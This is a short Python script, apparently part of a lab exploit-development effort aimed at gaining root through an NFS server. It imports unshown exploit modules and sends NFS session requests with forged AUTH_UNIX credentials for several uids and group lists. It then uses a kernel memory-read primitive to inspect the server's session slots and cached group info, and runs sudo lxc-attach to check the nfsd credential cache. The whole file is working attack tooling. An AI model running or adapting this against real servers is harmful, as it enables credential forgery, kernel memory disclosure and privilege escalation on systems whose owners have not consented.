#!/usr/bin/env python3
import os,sys,struct,time
HOST="10.0.3.50"; PORT=2049
os.environ["TF_KC"]="1"; os.environ.setdefault("TF_QUIET","1")
sys.argv=[sys.argv[0],HOST,str(PORT),"endgame"]
sys.path.insert(0,"/home/lab/nfs2root/experiments")
import tf2_endgame2 as T, zf_exploit3 as Z, chain2 as C2
K=T.KCX
ch=T._new_chain(); ch.fill96(why="uidstate")
sid,ca,re=ch.new_slot_session(100,42,"uidstate")
K=T.KCX
sl=K.sess(sid); print("sid",sid.hex(),"sess",sl,"gidbase",ch.ident.gid_base if ch.ident else None,flush=True)
for i,uid in enumerate([4242,9000,9100,20000,4242]):
    gids=[700000+i*14+k for k in range(14)]
    st=ch.cn.sequence(sid,1,0,i,cred=Z.cred_unix(uid,0,gids),label="pr")[0]
    a=K.q(sl+176+8*i); r=Z.parse_slot_bytes(K.read(a,C2.SLOT_SIZE))
    gi=r["gi"]; raw=K.read(gi,8) if gi else b""
    u,n=struct.unpack_from("<iI",raw,0) if len(raw)==8 else (None,None)
    print("uid=%d slot=%d st=%s gi=%#x usage=%s ngroups=%s flavor=%d"%(uid,i,Z.status_name(st),gi,u,n,r["flavor"]),flush=True)
    os.system("sudo -n lxc-attach -n nfsd -- grep -E '^%d ' /proc/net/rpc/auth.unix.gid/content || true"%uid)
